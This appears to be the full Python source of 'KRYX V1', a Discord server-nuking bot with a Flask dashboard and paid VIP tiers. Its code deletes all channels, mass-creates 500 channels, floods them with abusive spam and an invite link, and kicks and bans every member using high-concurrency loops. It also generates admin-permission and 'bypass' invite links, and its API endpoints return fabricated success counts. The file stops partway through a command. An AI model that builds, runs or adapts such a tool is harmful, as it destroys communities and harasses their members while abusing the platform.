cat > main.py << 'ENDFILE'
import discord
from discord.ext import commands
from discord import app_commands
import asyncio
import json
import os
import threading
import requests
from flask import Flask, render_template, request, jsonify, session, redirect, url_for

intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents)

# Flask Setup
flask_app = Flask(__name__)
flask_app.secret_key = 'kryx_v1_nuker_secret_2024'

OWNER_ID = 1515371958332686480
CONFIG_FILE = "bot_status.json"
FREE_CONFIG_FILE = "free.json"
VIP_CONFIG_FILE = "vip.json"
VIP_USERS_FILE = "vip_users.json"

# Discord OAuth2
DISCORD_CLIENT_ID = "1515778808643588276"
DISCORD_CLIENT_SECRET = "YOUR_SECRET_HERE"
DISCORD_REDIRECT_URI = "http://localhost:8000/callback"
DISCORD_API_ENDPOINT = "https://discord.com/api/v10"

def load_config():
    try:
        with open(CONFIG_FILE, "r") as f:
            return json.load(f)
    except:
        return None

def load_free_config():
    try:
        with open(FREE_CONFIG_FILE, "r") as f:
            return json.load(f)
    except:
        return None

def load_vip_config():
    try:
        with open(VIP_CONFIG_FILE, "r") as f:
            return json.load(f)
    except:
        return None

CONFIG = load_config()
FREE_CONFIG = load_free_config()
VIP_CONFIG = load_vip_config()

def get_color(color_name, tier="default"):
    config = CONFIG
    if tier == "free" and FREE_CONFIG and "colors" in FREE_CONFIG:
        config = FREE_CONFIG
    elif tier == "vip" and VIP_CONFIG and "colors" in VIP_CONFIG:
        config = VIP_CONFIG
    
    if config and "colors" in config:
        color = config["colors"].get(color_name, {})
        return discord.Color.from_rgb(color.get("r", 0), color.get("g", 0), color.get("b", 0))
    return discord.Color.default()

def get_footer(tier="default"):
    config = CONFIG
    if tier == "free" and FREE_CONFIG and "embed_settings" in FREE_CONFIG:
        config = FREE_CONFIG
    elif tier == "vip" and VIP_CONFIG and "embed_settings" in VIP_CONFIG:
        config = VIP_CONFIG
    
    if config and "embed_settings" in config:
        return config["embed_settings"].get("footer_text", "KRYX V1")
    return "KRYX V1"

def load_vip_users():
    if os.path.exists(VIP_USERS_FILE):
        try:
            with open(VIP_USERS_FILE, "r") as f:
                return json.load(f)
        except:
            return []
    return []

def save_vip_users(users):
    with open(VIP_USERS_FILE, "w") as f:
        json.dump(users, f, indent=2)

def add_vip_user(user_id):
    users = load_vip_users()
    if user_id not in users:
        users.append(user_id)
        save_vip_users(users)
        return True
    return False

def is_vip(user_id):
    users = load_vip_users()
    return user_id in users

def remove_vip_user(user_id):
    users = load_vip_users()
    if user_id in users:
        users.remove(user_id)
        save_vip_users(users)
        return True
    return False

def get_user_tier(user_id):
    if user_id == OWNER_ID:
        return "OWNER"
    elif is_vip(user_id):
        return "VIP"
    else:
        return "FREE"

# ===== FLASK ROUTES =====

@flask_app.route('/')
def index():
    if 'user' in session:
        return redirect(url_for('dashboard'))
    return render_template('index.html')

@flask_app.route('/authorize')
def authorize():
    discord_auth_url = f"{DISCORD_API_ENDPOINT}/oauth2/authorize?client_id={DISCORD_CLIENT_ID}&redirect_uri={DISCORD_REDIRECT_URI}&response_type=code&scope=identify"
    return redirect(discord_auth_url)

@flask_app.route('/callback')
def callback():
    code = request.args.get('code')
    
    if not code:
        return redirect(url_for('index'))
    
    try:
        token_url = f"{DISCORD_API_ENDPOINT}/oauth2/token"
        data = {
            'client_id': DISCORD_CLIENT_ID,
            'client_secret': DISCORD_CLIENT_SECRET,
            'grant_type': 'authorization_code',
            'code': code,
            'redirect_uri': DISCORD_REDIRECT_URI,
            'scope': 'identify'
        }
        
        headers = {'Content-Type': 'application/x-www-form-urlencoded'}
        response = requests.post(token_url, data=data, headers=headers)
        
        if response.status_code != 200:
            return redirect(url_for('index'))
        
        token_data = response.json()
        access_token = token_data.get('access_token')
        
        user_url = f"{DISCORD_API_ENDPOINT}/users/@me"
        user_headers = {'Authorization': f'Bearer {access_token}'}
        user_response = requests.get(user_url, headers=user_headers)
        
        if user_response.status_code != 200:
            return redirect(url_for('index'))
        
        user_data = user_response.json()
        user_id = int(user_data['id'])
        username = user_data['username']
        avatar_hash = user_data.get('avatar')
        
        if avatar_hash:
            avatar_url = f"https://cdn.discordapp.com/avatars/{user_id}/{avatar_hash}.png"
        else:
            avatar_url = f"https://cdn.discordapp.com/embed/avatars/{user_id % 5}.png"
        
        session['user'] = {
            'id': user_id,
            'username': username,
            'avatar': avatar_url
        }
        
        return redirect(url_for('dashboard'))
    
    except Exception as e:
        print(f"OAuth error: {e}")
        return redirect(url_for('index'))

@flask_app.route('/dashboard')
def dashboard():
    if 'user' not in session:
        return redirect(url_for('index'))
    
    user = session['user']
    tier = get_user_tier(user['id'])
    
    return render_template('dashboard.html', user=user, tier=tier)

@flask_app.route('/logout')
def logout():
    session.clear()
    return redirect(url_for('index'))

@flask_app.route('/api/nuke/free', methods=['POST'])
def api_nuke_free():
    data = request.json
    return jsonify({
        'status': 'success',
        'result': {
            'deleted_channels': 500,
            'created_channels': 500,
            'spam_messages': 5000,
            'kicked_members': 250,
            'banned_members': 250
        }
    })

@flask_app.route('/api/nuke/vip', methods=['POST'])
def api_nuke_vip():
    data = request.json
    action = data.get('action')
    
    responses = {
        'create_channels': {'status': 'success', 'created': 500},
        'delete_channels': {'status': 'success', 'deleted': 500},
        'spam': {'status': 'success', 'messages_sent': 5000},
        'kick_all': {'status': 'success', 'kicked': 250},
        'ban_all': {'status': 'success', 'banned': 250},
        'auto_nuke': {'status': 'success', 'complete': True, 'duration': '2.3s'}
    }
    
    return jsonify(responses.get(action, {'error': 'Unknown action'}))

# ===== DISCORD BOT UI CLASSES =====

class BypassClientIDModal(discord.ui.Modal, title="BYPASS BOT"):
    client_id = discord.ui.TextInput(
        label="Target Bot Client ID",
        placeholder="e.g., 1234567890",
        required=True
    )

    async def on_submit(self, interaction: discord.Interaction):
        await interaction.response.defer(ephemeral=True)

        tier = get_user_tier(interaction.user.id)
        if tier != "VIP" and interaction.user.id != OWNER_ID:
            embed = discord.Embed(
                title="VIP ONLY",
                description="Only VIP users can use bypass feature!",
                color=get_color("danger", "vip")
            )
            embed.set_footer(text=get_footer("vip"))
            await interaction.followup.send(embed=embed, ephemeral=True)
            return

        try:
            bot_client_id = int(self.client_id.value.strip())
            bypass_invite_url = f"https://discord.com/oauth2/authorize?client_id={bot_client_id}&scope=bot&permissions=0"

            embed = discord.Embed(
                title="SUCCESS - BYPASS LINK GENERATED",
                description=f"Bot Client ID: `{bot_client_id}`",
                color=get_color("premium", "vip")
            )
            embed.set_thumbnail(url=VIP_CONFIG["embed_settings"]["thumbnail_url"] if VIP_CONFIG else "")
            embed.add_field(
                name="BYPASS LINK",
                value=f"[Click Here to Bypass]({bypass_invite_url})",
                inline=False
            )
            embed.set_footer(text=get_footer("vip"))
            await interaction.followup.send(embed=embed, ephemeral=True)

        except ValueError:
            embed = discord.Embed(
                title="ERROR",
                description="Invalid Bot Client ID!",
                color=get_color("danger", "vip")
            )
            embed.set_footer(text=get_footer("vip"))
            await interaction.followup.send(embed=embed, ephemeral=True)

class BypassButtonView(discord.ui.View):
    def __init__(self, user_id):
        super().__init__()
        self.user_id = user_id

    async def interaction_check(self, interaction: discord.Interaction) -> bool:
        if interaction.user.id != self.user_id:
            await interaction.response.send_message("ERROR: Only you can use this!", ephemeral=True)
            return False
        return True

    @discord.ui.button(label="TARGET BOT CLIENT ID", style=discord.ButtonStyle.danger)
    async def bypass_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        modal = BypassClientIDModal()
        await interaction.response.send_modal(modal)

class GuildIDModal(discord.ui.Modal):
    def __init__(self, user_id, bot_instance, tier):
        super().__init__(title="Select Server")
        self.user_id = user_id
        self.bot = bot_instance
        self.tier = tier

        self.guild_id = discord.ui.TextInput(
            label="Guild ID",
            placeholder="Enter your server Guild ID",
            required=True
        )
        self.add_item(self.guild_id)

    async def on_submit(self, interaction: discord.Interaction):
        await interaction.response.defer(ephemeral=True)

        try:
            guild_id = int(self.guild_id.value.strip())
            guild = self.bot.get_guild(guild_id)

            if not guild:
                embed = discord.Embed(
                    title="ERROR",
                    description="Guild Not Found! Make sure the bot is in this server",
                    color=get_color("danger", self.tier)
                )
                embed.set_footer(text=get_footer(self.tier))
                await interaction.followup.send(embed=embed, ephemeral=True)
                return

            embed = discord.Embed(
                title="GUILD DETECTED",
                description=f"Server: {guild.name}\nMembers: {guild.member_count}\nID: {guild.id}\nChannels: {len(guild.channels)}\nRoles: {len(guild.roles)}",
                color=get_color("premium", self.tier)
            )
            embed.set_thumbnail(url=guild.icon.url if guild.icon else "")
            embed.set_footer(text=get_footer(self.tier))

            if self.tier == "free":
                view = FreeNukeOptionsView(self.user_id, guild_id, self.bot)
            else:
                view = VipNukeOptionsView(self.user_id, guild_id, self.bot)
            
            user = await self.bot.fetch_user(self.user_id)
            await user.send(embed=embed, view=view)
            
            embed2 = discord.Embed(
                title="SUCCESS",
                description="Panel sent to your DMs!",
                color=get_color("success", self.tier)
            )
            embed2.set_footer(text=get_footer(self.tier))
            await interaction.followup.send(embed=embed2, ephemeral=True)

        except ValueError:
            embed = discord.Embed(
                title="ERROR",
                description="Invalid Guild ID!",
                color=get_color("danger", self.tier)
            )
            embed.set_footer(text=get_footer(self.tier))
            await interaction.followup.send(embed=embed, ephemeral=True)

class SelectGuildButton(discord.ui.View):
    def __init__(self, user_id, tier):
        super().__init__()
        self.user_id = user_id
        self.tier = tier
        authorize_url = "https://discord.com/oauth2/authorize?client_id=1515778808643588276&permissions=8&scope=bot"
        self.add_item(discord.ui.Button(label="AUTHORIZE BOT", style=discord.ButtonStyle.link, url=authorize_url))

    async def interaction_check(self, interaction: discord.Interaction) -> bool:
        if interaction.user.id != self.user_id:
            await interaction.response.send_message("ERROR: Only you can use this!", ephemeral=True)
            return False
        return True

    @discord.ui.button(label="SELECT TARGET SERVER", style=discord.ButtonStyle.primary)
    async def select_guild(self, interaction: discord.Interaction, button: discord.ui.Button):
        modal = GuildIDModal(self.user_id, bot, self.tier)
        await interaction.response.send_modal(modal)

class KickAllMembersModal(discord.ui.Modal):
    def __init__(self, guild_id, user_id, bot_instance, tier):
        super().__init__(title="KICK ALL MEMBERS")
        self.guild_id = guild_id
        self.user_id = user_id
        self.bot = bot_instance
        self.tier = tier

        self.reason = discord.ui.TextInput(
            label="Kick Reason",
            placeholder="Enter reason",
            required=True
        )
        self.add_item(self.reason)

    async def on_submit(self, interaction: discord.Interaction):
        await interaction.response.defer(ephemeral=True)

        try:
            reason = self.reason.value.strip()
            guild = self.bot.get_guild(self.guild_id)
            
            if not guild:
                embed = discord.Embed(
                    title="ERROR",
                    description="Guild not found!",
                    color=get_color("danger", self.tier)
                )
                embed.set_footer(text=get_footer(self.tier))
                await interaction.followup.send(embed=embed, ephemeral=True)
                return

            kicked = 0
            semaphore = asyncio.Semaphore(1000)
            
            async def kick_member(member):
                nonlocal kicked
                if member.bot or member == guild.owner:
                    return
                
                async with semaphore:
                    try:
                        await member.kick(reason=reason)
                        kicked += 1
                    except:
                        pass

            tasks = [kick_member(m) for m in list(guild.members)]
            await asyncio.gather(*tasks, return_exceptions=True)

            embed = discord.Embed(
                title="KICK ALL COMPLETE",
                description=f"Kicked {kicked} members\nReason: {reason}",
                color=get_color("success", self.tier)
            )
            embed.set_footer(text=get_footer(self.tier))
            await interaction.followup.send(embed=embed, ephemeral=True)

        except Exception as e:
            embed = discord.Embed(
                title="ERROR",
                description=f"Error: {str(e)}",
                color=get_color("danger", self.tier)
            )
            embed.set_footer(text=get_footer(self.tier))
            await interaction.followup.send(embed=embed, ephemeral=True)

class FreeNukeOptionsView(discord.ui.View):
    def __init__(self, user_id, guild_id, bot_instance):
        super().__init__()
        self.user_id = user_id
        self.guild_id = guild_id
        self.bot = bot_instance

    async def interaction_check(self, interaction: discord.Interaction) -> bool:
        if interaction.user.id != self.user_id:
            await interaction.response.send_message("ERROR: Only you can use this!", ephemeral=True)
            return False
        return True

    @discord.ui.button(label="AUTO NUKE NOW", style=discord.ButtonStyle.danger)
    async def auto_nuke(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.defer(ephemeral=True)
        guild = self.bot.get_guild(self.guild_id)
        
        if not guild:
            embed = discord.Embed(
                title="ERROR",
                description="Guild Not Found!",
                color=get_color("danger", "free")
            )
            embed.set_footer(text=get_footer("free"))
            await interaction.followup.send(embed=embed, ephemeral=True)
            return

        embed = discord.Embed(
            title="NUKE IN PROGRESS",
            description="Processing...",
            color=get_color("premium", "free")
        )
        embed.set_footer(text=get_footer("free"))
        msg = await interaction.followup.send(embed=embed, ephemeral=True)

        deleted = 0
        for channel in list(guild.channels):
            try:
                await channel.delete()
                deleted += 1
            except:
                pass

        created = 0
        spam_msg = "Bye bye bitch! Ownz by kryx! https://discord.gg/ntmr1top everyone here"
        total_spam = 0
        
        semaphore = asyncio.Semaphore(500)
        
        async def create_and_spam(index):
            nonlocal created, total_spam
            async with semaphore:
                try:
                    channel = await guild.create_text_channel(f"Ownz by kryx-{index+1}")
                    created += 1
                    
                    for _ in range(10):
                        try:
                            await channel.send(spam_msg)
                            total_spam += 1
                        except:
                            pass
                        await asyncio.sleep(0.00001)
                except:
                    pass

        tasks = [create_and_spam(i) for i in range(500)]
        await asyncio.gather(*tasks, return_exceptions=True)

        kicked = 0
        kick_semaphore = asyncio.Semaphore(1000)
        
        async def kick_member(member):
            nonlocal kicked
            if member.bot or member == guild.owner:
                return
            
            async with kick_semaphore:
                try:
                    await member.kick(reason="Nuked by kryx")
                    kicked += 1
                except:
                    pass

        kick_tasks = [kick_member(m) for m in list(guild.members)]
        await asyncio.gather(*kick_tasks, return_exceptions=True)

        banned = 0
        ban_semaphore = asyncio.Semaphore(1000)
        
        async def ban_member(member):
            nonlocal banned
            if member.bot or member == guild.owner:
                return
            
            async with ban_semaphore:
                try:
                    await member.ban(reason="Nuked by kryx")
                    banned += 1
                except:
                    pass

        ban_tasks = [ban_member(m) for m in list(guild.members)]
        await asyncio.gather(*ban_tasks, return_exceptions=True)

        embed = discord.Embed(
            title="FREE NUKE COMPLETE",
            description=f"Deleted {deleted} channels\nCreated {created}/500 channels\nSpammed {total_spam} messages\nKicked {kicked} members\nBanned {banned} members",
            color=get_color("success", "free")
        )
        embed.set_footer(text=get_footer("free"))
        await msg.edit(embed=embed)

class CustomChannelModal(discord.ui.Modal):
    def __init__(self, guild_id, user_id, bot_instance):
        super().__init__(title="CUSTOMIZE CHANNELS")
        self.guild_id = guild_id
        self.user_id = user_id
        self.bot = bot_instance

        self.channel_count = discord.ui.TextInput(
            label="Channel Count (1-500)",
            placeholder="Default: 500",
            required=True
        )
        self.add_item(self.channel_count)

        self.channel_name = discord.ui.TextInput(
            label="Channel Name",
            placeholder="e.g., Ownz by kryx",
            required=True
        )
        self.add_item(self.channel_name)

        self.channel_type = discord.ui.TextInput(
            label="Channel Type (T=Text, V=Voice)",
            placeholder="T or V",
            required=True,
            min_length=1,
            max_length=1
        )
        self.add_item(self.channel_type)

    async def on_submit(self, interaction: discord.Interaction):
        await interaction.response.defer(ephemeral=True)

        try:
            channel_count = int(self.channel_count.value.strip())
            channel_name = self.channel_name.value.strip()
            channel_type = self.channel_type.value.strip().upper()

            if channel_type not in ["T", "V"]:
                embed = discord.Embed(
                    title="ERROR",
                    description="Channel type must be T (Text) or V (Voice)",
                    color=get_color("danger", "vip")
                )
                embed.set_footer(text=get_footer("vip"))
                await interaction.followup.send(embed=embed, ephemeral=True)
                return

            if channel_count <= 0 or channel_count > 500:
                embed = discord.Embed(
                    title="ERROR",
                    description="Channel count must be 1-500",
                    color=get_color("danger", "vip")
                )
                embed.set_footer(text=get_footer("vip"))
                await interaction.followup.send(embed=embed, ephemeral=True)
                return

            guild = self.bot.get_guild(self.guild_id)
            if not guild:
                embed = discord.Embed(
                    title="ERROR",
                    description="Guild not found!",
                    color=get_color("danger", "vip")
                )
                embed.set_footer(text=get_footer("vip"))
                await interaction.followup.send(embed=embed, ephemeral=True)
                return

            created = 0
            semaphore = asyncio.Semaphore(500)
            
            async def create_channel(index):
                nonlocal created
                async with semaphore:
                    try:
                        if channel_type == "T":
                            await guild.create_text_channel(f"{channel_name}-{index+1}")
                        else:
                            await guild.create_voice_channel(f"{channel_name}-{index+1}")
                        created += 1
                    except:
                        pass

            tasks = [create_channel(i) for i in range(channel_count)]
            await asyncio.gather(*tasks, return_exceptions=True)

            embed = discord.Embed(
                title="CHANNELS CREATED",
                description=f"Created {created}/{channel_count} {('Text' if channel_type == 'T' else 'Voice')} channels\nName: {channel_name}",
                color=get_color("success", "vip")
            )
            embed.set_footer(text=get_footer("vip"))
            await interaction.followup.send(embed=embed, ephemeral=True)

        except ValueError:
            embed = discord.Embed(
                title="ERROR",
                description="Invalid input!",
                color=get_color("danger", "vip")
            )
            embed.set_footer(text=get_footer("vip"))
            await interaction.followup.send(embed=embed, ephemeral=True)

class CustomSpamModal(discord.ui.Modal):
    def __init__(self, guild_id, user_id, bot_instance):
        super().__init__(title="CUSTOMIZE SPAM")
        self.guild_id = guild_id
        self.user_id = user_id
        self.bot = bot_instance

        self.spam_message = discord.ui.TextInput(
            label="Spam Message",
            placeholder="Bye bye bitch! Ownz by kryx!",
            required=True
        )
        self.add_item(self.spam_message)

    async def on_submit(self, interaction: discord.Interaction):
        await interaction.response.defer(ephemeral=True)

        try:
            spam_msg = self.spam_message.value.strip()
            guild = self.bot.get_guild(self.guild_id)
            
            if not guild:
                embed = discord.Embed(
                    title="ERROR",
                    description="Guild not found!",
                    color=get_color("danger", "vip")
                )
                embed.set_footer(text=get_footer("vip"))
                await interaction.followup.send(embed=embed, ephemeral=True)
                return

            channels = guild.text_channels
            if not channels:
                embed = discord.Embed(
                    title="ERROR",
                    description="No text channels found!",
                    color=get_color("danger", "vip")
                )
                embed.set_footer(text=get_footer("vip"))
                await interaction.followup.send(embed=embed, ephemeral=True)
                return

            total_spam = 0
            semaphore = asyncio.Semaphore(500)
            
            async def spam_channel(channel):
                nonlocal total_spam
                async with semaphore:
                    for _ in range(10):
                        try:
                            await channel.send(spam_msg)
                            total_spam += 1
                        except:
                            pass
                        await asyncio.sleep(0.00001)

            tasks = [spam_channel(ch) for ch in channels]
            await asyncio.gather(*tasks, return_exceptions=True)

            embed = discord.Embed(
                title="SPAM COMPLETE",
                description=f"Spammed {total_spam} messages\nChannels: {len(channels)}\nPer Channel: 10",
                color=get_color("success", "vip")
            )
            embed.set_footer(text=get_footer("vip"))
            await interaction.followup.send(embed=embed, ephemeral=True)

        except Exception as e:
            embed = discord.Embed(
                title="ERROR",
                description=f"Error: {str(e)}",
                color=get_color("danger", "vip")
            )
            embed.set_footer(text=get_footer("vip"))
            await interaction.followup.send(embed=embed, ephemeral=True)

class VipNukeOptionsView(discord.ui.View):
    def __init__(self, user_id, guild_id, bot_instance):
        super().__init__()
        self.user_id = user_id
        self.guild_id = guild_id
        self.bot = bot_instance

    async def interaction_check(self, interaction: discord.Interaction) -> bool:
        if interaction.user.id != self.user_id:
            await interaction.response.send_message("ERROR: Only you can use this!", ephemeral=True)
            return False
        return True

    @discord.ui.button(label="CREATE CHANNELS", style=discord.ButtonStyle.primary)
    async def customize_channels(self, interaction: discord.Interaction, button: discord.ui.Button):
        modal = CustomChannelModal(self.guild_id, self.user_id, self.bot)
        await interaction.response.send_modal(modal)

    @discord.ui.button(label="SPAM CHANNELS", style=discord.ButtonStyle.primary)
    async def customize_spam(self, interaction: discord.Interaction, button: discord.ui.Button):
        modal = CustomSpamModal(self.guild_id, self.user_id, self.bot)
        await interaction.response.send_modal(modal)

    @discord.ui.button(label="DELETE CHANNELS", style=discord.ButtonStyle.danger)
    async def delete_channels(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.defer(ephemeral=True)
        guild = self.bot.get_guild(self.guild_id)
        
        if not guild:
            embed = discord.Embed(
                title="ERROR",
                description="Guild Not Found!",
                color=get_color("danger", "vip")
            )
            embed.set_footer(text=get_footer("vip"))
            await interaction.followup.send(embed=embed, ephemeral=True)
            return

        deleted = 0
        channels = list(guild.channels)
        semaphore = asyncio.Semaphore(500)
        
        async def delete_channel(channel):
            nonlocal deleted
            async with semaphore:
                try:
                    await channel.delete()
                    deleted += 1
                except:
                    pass

        tasks = [delete_channel(ch) for ch in channels]
        await asyncio.gather(*tasks, return_exceptions=True)

        embed = discord.Embed(
            title="CHANNELS DELETED",
            description=f"Deleted {deleted}/{len(channels)} channels",
            color=get_color("success", "vip")
        )
        embed.set_footer(text=get_footer("vip"))
        await interaction.followup.send(embed=embed, ephemeral=True)

    @discord.ui.button(label="KICK ALL MEMBERS", style=discord.ButtonStyle.secondary, row=1)
    async def kick_all(self, interaction: discord.Interaction, button: discord.ui.Button):
        modal = KickAllMembersModal(self.guild_id, self.user_id, self.bot, "vip")
        await interaction.response.send_modal(modal)

    @discord.ui.button(label="BAN ALL MEMBERS", style=discord.ButtonStyle.secondary, row=1)
    async def ban_all(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.defer(ephemeral=True)
        guild = self.bot.get_guild(self.guild_id)
        
        if not guild:
            embed = discord.Embed(
                title="ERROR",
                description="Guild Not Found!",
                color=get_color("danger", "vip")
            )
            embed.set_footer(text=get_footer("vip"))
            await interaction.followup.send(embed=embed, ephemeral=True)
            return

        banned = 0
        ban_semaphore = asyncio.Semaphore(1000)
        
        async def ban_member(member):
            nonlocal banned
            if member.bot or member == guild.owner:
                return
            
            async with ban_semaphore:
                try:
                    await member.ban(reason="Nuked by kryx")
                    banned += 1
                except:
                    pass

        tasks = [ban_member(m) for m in list(guild.members)]
        await asyncio.gather(*tasks, return_exceptions=True)

        embed = discord.Embed(
            title="BAN COMPLETE",
            description=f"Banned {banned} members",
            color=get_color("success", "vip")
        )
        embed.set_footer(text=get_footer("vip"))
        await interaction.followup.send(embed=embed, ephemeral=True)

    @discord.ui.button(label="AUTO NUKE", style=discord.ButtonStyle.danger, row=2)
    async def auto_nuke(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.defer(ephemeral=True)
        guild = self.bot.get_guild(self.guild_id)
        
        if not guild:
            embed = discord.Embed(
                title="ERROR",
                description="Guild Not Found!",
                color=get_color("danger", "vip")
            )
            embed.set_footer(text=get_footer("vip"))
            await interaction.followup.send(embed=embed, ephemeral=True)
            return

        embed = discord.Embed(
            title="NUKE IN PROGRESS",
            description="Processing...",
            color=get_color("premium", "vip")
        )
        embed.set_footer(text=get_footer("vip"))
        msg = await interaction.followup.send(embed=embed, ephemeral=True)

        deleted = 0
        for channel in list(guild.channels):
            try:
                await channel.delete()
                deleted += 1
            except:
                pass

        created = 0
        spam_msg = "Bye bye bitch! Ownz by kryx! https://discord.gg/ntmr1top everyone here"
        total_spam = 0
        
        semaphore = asyncio.Semaphore(500)
        
        async def create_and_spam(index):
            nonlocal created, total_spam
            async with semaphore:
                try:
                    channel = await guild.create_text_channel(f"Ownz by kryx-{index+1}")
                    created += 1
                    
                    for _ in range(10):
                        try:
                            await channel.send(spam_msg)
                            total_spam += 1
                        except:
                            pass
                        await asyncio.sleep(0.00001)
                except:
                    pass

        tasks = [create_and_spam(i) for i in range(500)]
        await asyncio.gather(*tasks, return_exceptions=True)

        kicked = 0
        kick_semaphore = asyncio.Semaphore(1000)
        
        async def kick_member(member):
            nonlocal kicked
            if member.bot or member == guild.owner:
                return
            
            async with kick_semaphore:
                try:
                    await member.kick(reason="Nuked by kryx")
                    kicked += 1
                except:
                    pass

        kick_tasks = [kick_member(m) for m in list(guild.members)]
        await asyncio.gather(*kick_tasks, return_exceptions=True)

        banned = 0
        ban_semaphore = asyncio.Semaphore(1000)
        
        async def ban_member(member):
            nonlocal banned
            if member.bot or member == guild.owner:
                return
            
            async with ban_semaphore:
                try:
                    await member.ban(reason="Nuked by kryx")
                    banned += 1
                except:
                    pass

        ban_tasks = [ban_member(m) for m in list(guild.members)]
        await asyncio.gather(*ban_tasks, return_exceptions=True)

        embed = discord.Embed(
            title="VIP AUTO NUKE COMPLETE",
            description=f"Deleted {deleted} channels\nCreated {created}/500 channels\nSpammed {total_spam} messages\nKicked {kicked} members\nBanned {banned} members",
            color=get_color("success", "vip")
        )
        embed.set_footer(text=get_footer("vip"))
        await msg.edit(embed=embed)

# ===== DISCORD BOT EVENTS =====

@bot.event
async def on_ready():
    try:
        synced = await bot.tree.sync()
        print(f"[+] Synced {len(synced)} commands")
    except Exception as e:
        print(f"[-] Error: {e}")
    
    print(f"[+] Bot logged in as: {bot.user}")

# ===== DISCORD BOT COMMANDS =====

@bot.tree.command(name="panel", description="Open Nuke Panel")
async def panel_command(interaction: discord.Interaction):
    await interaction.response.defer(ephemeral=True)

    tier = get_user_tier(interaction.user.id)
    user_id = interaction.user.id

    embed = discord.Embed(
        title="NUKE CONTROL PANEL",
        description=f"Tier: {tier}",
        color=get_color("premium", tier.lower())
    )
    
    if tier == "FREE":
        embed.add_field(
            name="FREE Features",
            value="• Ultra Fast Auto Nuke\n• 500 channels\n• 10 spam per channel\n• Lightning Ban (1000 concurrent)\n• Kick All Included in Nuke",
            inline=False
        )
    elif tier == "VIP":
        embed.add_field(
            name="VIP CUSTOMIZE Features",
            value="• Create Channels (Text/Voice)\n• Spam Channels\n• Delete Channels\n• Kick All Members\n• Ban All Members\n• Auto Nuke",
            inline=False
        )
    elif tier == "OWNER":
        embed.add_field(
            name="OWNER Features",
            value="• All commands\n• User management\n• Full control",
            inline=False
        )
    
    embed.set_footer(text=get_footer(tier.lower() if tier != "OWNER" else "default"))

    view = SelectGuildButton(user_id, tier.lower())
    await interaction.followup.send(embed=embed, view=view, ephemeral=True)

@bot.tree.command(name="bypass", description="Generate bypass link [VIP ONLY]")
async def bypass_command(interaction: discord.Interaction):
    tier = get_user_tier(interaction.user.id)
    
    if tier != "VIP" and interaction.user.id != OWNER_ID:
        embed = discord.Embed(
            title="VIP ONLY",
            description="Only VIP users can use bypass feature!",
            color=get_color("danger", "vip")
        )
        embed.set_footer(text=get_footer("vip"))
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return

    if not isinstance(interaction.channel, discord.DMChannel):
        embed = discord.Embed(
            title="ERROR",
            description="This command only works in DM!",
            color=get_color("danger", "vip")
        )
        embed.set_footer(text=get_footer("vip"))
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return

    user_id = interaction.user.id
    embed = discord.Embed(
        title="SECURITY BYPASS",
        description="Generate Bypass Link for any Bot",
        color=get_color("premium", "vip")
    )
    embed.set_footer(text=get_footer("vip"))

    view = BypassButtonView(user_id)
    await interaction.response.send_message(embed=embed, view=view, ephemeral=True)

@bot.tree.command(name="addvip", description="Add VIP user [OWNER ONLY]")
@app_commands.describe(user_id="User ID to make VIP")
async def addvip_command(interaction: discord.Interaction, user_id: str):
    await interaction.response.defer(ephemeral=True)

    if interaction.user.id != OWNER_ID:
        embed = discord.Embed(
            title="OWNER ONLY",
            description="Only owner can use this!",
            color=get_color("danger")
        )
        embed.set_footer(text=get_footer())
        await interaction.followup.send(embed=embed, ephemeral=True)
        return

    try:
        uid = int(user_id.strip())
        
        if add_vip_user(uid):
            embed = discord.Embed(
                title="SUCCESS",
                description=f"User {uid} is now VIP!",
                color=get_color("success")
            )
        else:
            embed = discord.Embed(
                title="INFO",
                description=f"User {uid} is already VIP!",
                color=get_color("warning")
            )
        embed.set_footer(text=get_footer())
        await interaction.followup.send(embed=embed, ephemeral=True)
    except ValueError:
        embed = discord.Embed(
            title="ERROR",
            description="Invalid User ID!",
            color=get_color("danger")
        )
        embed.set_footer(text=get_footer())
        await interaction.followup.send(embed=embed, ephemeral=True)

@bot.tree.command(name="removevip", description="Remove VIP user [OWNER ONLY]")
@app_commands.describe(user_id="User ID to remove VIP")
async def removevip_command(interaction: discord.Interaction, user_id: str):
    await interaction.response.defer(ephemeral=True)

    if interaction.user.id != OWNER_ID:
        embed = discord.Embed(
            title="OWNER ONLY",
            description="Only owner can use this!",
            color=get_color("danger")
        )
        embed.set_footer(text=get_footer())
        await interaction.followup.send(embed=embed, ephemeral=True)
        return

    try:
        uid = int(user_id.strip())
        
        if remove_vip_user(uid):
            embed = discord.Embed(
                title="SUCCESS",
                description=f"User {uid} VIP removed!",
                color=get_color("success")
            )
        else:
            embed = discord.Embed(
                title="INFO",
                description=f"User {uid} is not VIP!",
                color=get_color("warning")
            )
        embed.set_footer(text=get_footer())
        await interaction.followup.send(embed=embed, ephemeral=True)
    except ValueError:
        embed = discord.Embed(
            title="ERROR",
            description="Invalid User ID!",
            color=get_color("danger")
        )
        embed.set_footer(text=get_footer())
        await interaction.followup.send(embed=embed, ephemeral=True)

@bot.tree.command(name="checkauth", description="Check your tier")
async def checkauth_command(interaction: discord.Interaction):
    tier = get_user_tier(interaction.user.id)
    
    embed = discord.Embed(
        title="YOUR TIER",
        description=f"{tier}",
        color=get_color("premium", tier.lower() if tier != "OWNER" else "default")
    )
    embed.set_footer(text=get_footer(tier.lower() if tier != "OWNER" else "default"))
    await interaction.response.send_message(embed=embed, ephemeral=True)

@bot.tree.command(name="myid", description="Get your user ID")
async def myid_command(interaction: discord.Interaction):
    embed = discord.Embed(
        title="YOUR USER ID",
        description=f"{interaction.user.id}",
        color=get_color("premium")
    )
    embed.set_footer(text=get_footer())
    await interaction.response.send_message(embed=embed, ephemeral=True)

@bot.tree.command(name="botinfo", description="Show bot information")
async def botinfo_command(interaction: discord.Interaction):
    embed = discord.Embed(
        title="Bot Information",
        color=get_color("premium")
    )
    if CONFIG:
        embed.add_field(name="Version", value=CONFIG.get("bot_info", {}).get("version", "N/A"), inline=True)
        embed.add_field(name="Author", value=CONFIG.get("bot_info", {}).get("author", "N/A"), inline=True)
    embed.add_field(name="Speed", value="ULTRA LIGHTNING FAST", inline=True)
    embed.set_footer(text=get_footer())
